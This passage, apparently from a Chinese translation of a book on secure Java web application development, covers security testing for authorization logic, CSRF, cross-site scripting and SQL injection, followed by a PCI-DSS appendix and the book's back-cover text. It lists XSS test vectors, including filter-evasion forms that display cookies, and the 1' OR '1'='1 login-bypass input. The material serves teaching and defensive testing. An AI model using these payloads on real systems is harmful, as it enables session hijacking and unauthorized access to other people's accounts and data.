##### 12.2.2.9 测试授权中有缺陷的业务逻辑实现

授权的业务逻辑实现是 Web 应用程序安全中复杂且非常重要的一个方面。如果不了解应用程序，很难评估授权的业务逻辑实现。授权的业务逻辑实现涉及了解应用程序中存在的各种用户角色，并根据规则了解每个用户角色获得的访问权限。例如，在电子商务应用程序中，可能存在库存数据录入员和主管等角色。数据录入员理想情况下应能够创建库存主数据，如库存项目名称、数量、价格等。主管应查看数据录入员输入的数据，并在其更新到电子商务网站之前批准。如果允许数据录入员在 Web 应用程序中创建和批准详细信息，那么这就是授权业务逻辑实现中的一个缺陷。测试人员应能够了解应用程序的各种用户角色，并识别 Web 应用程序授权系统中的任何漏洞。

##### 12.2.2.10 测试跨站点请求伪造

导致跨站点请求伪造（CSRF）攻击的 Web 应用程序漏洞是一种难以测试的漏洞。CSRF 是一种攻击，攻击者可以强制用户在不知情的情况下请求 Web 应用程序执行某些操作——例如，如果用户已登录银行应用程序，同时登录电子邮件，并收到一个毫无戒心的用户点击的 URI。该 URI 实际上是向银行应用程序发出的 HTTP 请求，用于将合法用户银行账户中的资金转移到攻击者的银行账户。此攻击之所以成功，是因为合法用户已登录应用程序，并且请求在此时发起，从而表面上未绕过任何访问控制，而是发起一个幻影请求，通过强制代表用户执行操作来攻破用户账户。测试人员必须查找对 Web 应用程序执行操作的 HTTP GET 请求。GET 请求最容易模拟，因为它们是 URL 的一部分，并且 URL 可以轻松嵌入为电子邮件、文档或另一个网页中的超链接，只需点击按钮，GET 请求就会发送到 Web 应用程序，攻击即成功。攻击者还可以使用带有超链接的图像来针对 Web 应用程序发起 CSRF 攻击。

#### 12.2.3 测试数据验证

##### 12.2.3.1 测试跨站点脚本漏洞

跨站点脚本（XSS）是最具危害性的 Web 应用程序漏洞之一。如前所述（在第 5 章和第 10 章中探讨过），XSS 可能对 Web 应用程序造成毁灭性后果，从会话劫持到应用程序的拒绝服务攻击。当今存在两种重要的 XSS 攻击类型：存储型 XSS 和反射型 XSS。测试人员必须检查 Web 应用程序中所有这些类型的 XSS 漏洞，以进行全面评估。

###### 12.2.3.1.1 存储型 XSS

存储型 XSS 是最危险的 XSS 攻击类型。当攻击者能够将恶意脚本注入应用程序输入字段，并且该输入存储在数据库中，每次页面被访问或以其他方式由应用程序调用时都会执行，此时就会发生存储型 XSS。





存储型 XSS 攻击之所以成功，是因为缺乏用户输入验证和输出编码。应用程序将输入解释为 HTML，因此会执行恶意脚本，从而导致成功的 XSS 攻击——例如，一个允许用户输入关于其旅行经历的评论并在 Web 应用程序上预订旅行套餐的旅游 Web 应用程序。如果该站点易受存储型 XSS 攻击，攻击者可能能够输入恶意 JavaScript，将用户重定向到攻击者的页面，从此页面将恶意软件下载到用户的系统上，或控制用户的浏览器。攻击可能发生的方式如下：

- 合法用户将对应用程序进行身份验证并登录。
- 用户单击其选择的目的地链接以阅读评论。
- 页面加载后，攻击者输入的恶意脚本立即执行，用户被重定向到另一个站点，恶意软件将下载到其系统上。

上述示例是存储型 XSS 攻击中可能发生的众多可能性之一。

###### 12.2.3.1.2 反射型 XSS

反射型 XSS 是一种攻击，攻击者将恶意输入输入到 Web 应用程序的输入字段中，脚本在不将值存储在数据库或文件中的情况下执行。反射型 XSS 是当今世界上最常见的 XSS 类型，也是最具危害性的 Web 应用程序漏洞。反射型 XSS 通常用于网络钓鱼攻击，网络钓鱼者在 Web 应用程序中发现 XSS 漏洞，并将恶意 URI 发送给毫无戒心的浏览器用户，这些用户被引导至该 URI；当用户访问该站点时，脚本会执行，并将用户的会话详细信息传输给攻击者，攻击者可以使用会话 ID 以合法用户身份登录应用程序。第 5 章详细解释了基于 XSS 的网络钓鱼攻击。

测试人员应使用下一节中描述的某些 XSS 向量，来测试应用程序中的存储型和反射型 XSS 漏洞。

###### 12.2.3.1.3 基本 XSS 向量

测试人员需要对存储数据库中信息的输入字段执行验证检查——例如，允许应用程序编辑名、姓、地址和图片等详细信息的字段，以及其他字段。如果输入验证薄弱或不存在，测试人员还可以使用单选按钮和复选框等非文本字段执行 XSS。测试人员应尝试输入如下的 XSS 攻击向量：

```
<script>alert(document.cookie)</script>
```

图 12.12 显示了攻击者注入的恶意 JavaScript 的执行过程，该脚本会被执行。

###### 12.2.3.1.4 过滤规避 XSS 向量

我们已经知道，用户输入验证是防止 Web 应用程序遭受 XSS 攻击的方法之一。但是，开发人员经常采用薄弱的输入验证

![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_295_0.png)

图 12.12 易受攻击的 Web 应用程序正在执行基本 XSS 向量。

例程，例如黑名单（禁止已知的恶意输入），如使用 "<" 或 ">" 或 <script> 标签。有几种 XSS 攻击是为了绕过这些过滤器而创建的，例如将恶意输入 <script>alert('XSS')</script> 编码为以下形式：

```
%3Cscript%3Ealert('XSS')%3C%2Fscript%3E
```

这是恶意 JavaScript 的编码版本，在绕过旨在禁止 <script> 或其他 JavaScript 方法（如 alert 等）的各种黑名单过滤器后将被执行。有几种 XSS 向量无需 <script> 标签即可执行。一些 XSS 向量在嵌入到其他 HTML 标签（如 IMG、BODY 和 META）中时会执行。示例如下：

```
<body onload=;;;;;;;;;;;;;;;;;;;;alert('XSS:'+document.cookie);;;;
```

上述向量在页面加载时执行 JavaScript。这会显示文本 XSS 和提供给用户的 Cookie 值。图 12.13 显示了攻击的实际情况。

不使用脚本标签的 XSS 攻击的另一个示例如下：

```
<IFRAME SRC="javascript:alert('XSS:'+document.cookie);"></IFRAME>
```

此攻击将 IFRAME 注入 Web 应用程序，并显示文本 XSS，后跟会话 Cookie。图 12.14 显示了攻击的实际情况。

互联网上有多种 XSS 向量可用。由于 XSS 本质上依赖于浏览器及其对 HTML 和 JavaScript 的呈现，因此某些 XSS 向量仅适用于特定的浏览器类型。安全专家 Robert Rsnake Hansen 拥有一份 XSS 速查表，被认为是一套详尽的 XSS 攻击向量集合，测试人员和研究人员可以使用它来测试 Web 应用程序的 XSS 漏洞。

![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_295_1.png)

图 12.13 使用 BODY 标签执行 XSS 攻击。

XSS 速查表可在 http://www.ha.ckers.org/xss.html 上找到。

![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_296_0.png)

图 12.14 将 IFRAME HTML 标签用作 XSS 向量。

##### 12.2.3.2 测试 SQL 注入漏洞

SQL 注入以对 Web 应用程序发起最具破坏性的攻击而臭名昭著。SQL 注入也在第 5 章和第 10 章中有所讨论。在 SQL 注入攻击中，攻击者将 SQL 查询注入或输入到应用程序的输入字段中，并能够从数据库中提取敏感信息，这是针对数据库的精心构建查询的结果。数据库是 Web 应用程序用于其 CRUD 操作所访问的信息仓库。SQL 注入依赖于 Web 应用程序对 SQL 命令的错误解析，即用户输入被应用程序解析为 SQL 命令，从而导致 SQL 注入。

测试人员可以运行的第一个测试是在输入字段中连同输入一起输入 (') 或 (")。 (') 用作字符串终止符， (") 用于指示 SQL 语句的结束。如果应用程序不过滤以下字符，则应用程序将抛出错误或异常。此错误本质上表明，由于存在动态生成的 SQL 语句的一部分字符，应用程序无法创建 SQL。易受攻击的应用程序错误页面会抛出详细的错误消息，其中突出显示 SQL 异常，以及完整的堆栈跟踪和发生异常条件的行。

SQL 注入也被用于绕过身份验证机制。例如，Java 应用程序生成一个 SQL 语句，以验证用户输入的用户名和密码是否与用户名和密码数据库匹配。易受攻击的 SQL 语句可能如下所示：

```
*SELECT * FROM USERS where username = '' + request.
getParameter("username") + '' AND password = '' + request.
getParameter("password") + ''
```

此类语句易受 SQL 注入攻击，因为它们从用户输入动态生成 SQL 查询，且对用户输入几乎没有或没有过滤。测试人员可以通过在用户名和密码输入字段中输入以下用户输入来测试身份验证机制：

- 1' OR '1'='1

将动态生成的查询如下：

```
SELECT * FROM USERS where username = '1' OR '1'=1 AND PASSWORD = '1' OR '1'=1
```

此查询绕过了应用程序的身份验证系统，因为 '1=1 是一个始终为真的条件，数据库查询将使测试人员可以访问用户表。

可以执行的另一种攻击是针对应用程序的电子邮件-密码功能。应用程序提供一个输入字段，用户必须在其中输入有效注册的电子邮件，以便将忘记的密码发送给用户。易受攻击的应用程序将按如下方式构建语句：

```
"SELECT email from users where email = '" + request.getParameter(email) + "' '"
```

测试人员可以输入与上面给出的相同的攻击向量，以绕过电子邮件-密码功能提供的控制，并危及 Web 应用程序中的用户表。

本节中介绍的 SQL 注入攻击可能比这些要先进得多。有几起攻击案例中，由于 SQL 注入加上数据库上不当的访问控制设置，导致数据库被删除。SQL 注入本身是一个相当详尽的主题，需要补充阅读才能对测试领域提供更深入的见解。

### 12.3 总结

在本章中，我们首先探讨了组织或个人可以采用的评估 Web 应用程序安全性的方法。作为 Web 应用程序安全测试的一部分，我们深入探讨了 Web 应用程序黑盒测试和白盒测试的概念，以了解 Web 应用程序安全测试的不同维度，重点关注黑盒测试，探索漏洞评估和渗透测试。突出并解释了可用于对 Web 应用程序进行漏洞评估和渗透测试的某些工具。详细探讨了实用的安全测试技术。详细讨论了信息收集和枚举、Web 应用程序访问控制测试以及数据验证测试。




## 附录 A：支付卡行业标准（PCI-DSS 和 PA-DSS）的应用安全指南

PCI 标准在当今的信息安全与合规领域占据了极其重要的地位。该标准的目标是保护全球组织存储、处理或传输的敏感持卡人信息。PCI 标准分为支付卡行业数据安全标准（PCI-DSS）和支付应用数据安全标准（PA-DSS）。PCI-DSS 是父标准，适用于存储、处理或传输持卡人信息的组织，而 PA-DSS 适用于作为卡片授权或结算过程一部分的商业转售应用程序。PCI-DSS 包含 12 项要求，涵盖信息安全的所有方面，包括网络安全要求、访问控制、加密和数据保护、日志记录和日志管理，以及风险管理、安全策略和程序、物理安全等其他措施。PA-DSS 是 PCI-DSS 的子集，仅涉及将在持卡人数据环境中部署的应用程序的安全实现和文档要求。

应用程序是 PCI 标准合规性的重要方面。标准的所有安全要求，例如访问控制、加密/数据保护和日志记录，均适用于应用程序，如同适用于操作系统、网络设备等一样。本书已突出显示与应用程序安全相关的 PCI 标准的相关章节。其中一些章节如下：

- 第 5.3.2 节概述了 PCI 标准，向读者介绍了标准（以及其他相关安全合规标准）。本节提供了标准概述，并探讨了与 Web 应用程序安全相关的标准的一些重要要求。

第 7.3.1 节深入探讨了 PCI 标准的 Web 应用程序访问控制要求。该节详细说明了与访问控制相关的 PCI 标准的具体要求，并详细介绍了这些要求的实施做法。

第 8.2.6 节涉及通过 Web 应用程序存储的组织持卡人数据的保护。第 8.2.6.1 节详细说明了与加密和其他数据保护技术（如截断和哈希）相关的 PCI 标准要求，用于保护静态持卡人信息。本节讨论了 PCI 标准的要求 3 及其实施做法。本节还探讨了要求 4 的某些部分，这些部分要求使用加密传输敏感信息（如持卡人信息）。

第 9.3 节详细介绍了参考 PCI 标准的 Web 应用程序日志记录和日志管理实施。PCI 标准要求 10 指定的各种日志记录要求已被深入探讨，并突出了相应的实施做法。

第 11 章涉及 Web 应用程序的安全测试，第 11.2.4 节广泛讨论了标准的漏洞评估和渗透测试要求。PCI 标准的要求 11 几乎专门用于测试组织 IT 基础设施的漏洞并定期执行渗透测试。本节详细介绍了描述这些要求的标准相关部分，还深入探讨了本章其他章节中突出的实施做法。

> 鉴于 Java 是全球企业应用程序开发的首选平台，本书通过彻底且清晰地概括如此关键平台的安全要求，填补了长期存在的空白。我深信，这项工作将对包括 Java 开发人员、架构师和学生在内的广大读者群大有裨益。
> —Kris Gopalakrishnan, 首席执行官，Infosys Technologies Ltd.

> ...构建应用程序安全计划时涵盖所有基本主题的绝佳资源。
> —Ed Bellis, 首席信息安全官，Orbitz Worldwide

使用 Java 编程平台封装 Web 开发的安全要求，*用于 Web 应用程序开发的安全 Java* 涵盖安全编程、风险评估和威胁建模，解释如何将这些做法集成到安全软件开发生命周期中。

从风险评估阶段到概念验证阶段，本书详细介绍了安全 Web 应用程序开发流程。作者为 Web 应用程序开发中的访问控制、密码学、日志记录、安全编码以及身份验证和授权提供了深入的实施指导和最佳实践。在讨论最新的应用程序漏洞利用和安全漏洞时，他们考察了针对这些多种多样的威胁保护 Web 应用程序的各种选项和保护机制。本书分为四个部分：

- 1. 清晰展示 Web 应用程序日益扩大的影响力
- 2. 探索安全 Web 应用程序开发的基础及风险管理流程
- 3. 深入探讨使用 Java EE 进行战术 Web 应用程序安全开发
- 4. 通过 Web 应用程序安全测试进行广泛防御

这本完整的参考书包括一家面临 Web 应用程序安全挑战的电子商务公司的案例研究，以及测试 Web 应用程序安全性的具体技术。本书重点介绍了用于 Web 应用程序安全测试的最先进的工具，并提供了关于如何满足重要安全合规要求（包括 PCI-DSS、PA-DSS、HIPAA 和 GLBA）的宝贵见解。本书还包含一个附录，涵盖了 PCI 安全标准的应用安全指南。

访问本书的网站 (http://www.secure-java.com) 以观看视频演示、联系作者并了解 Java 安全领域的最新进展。
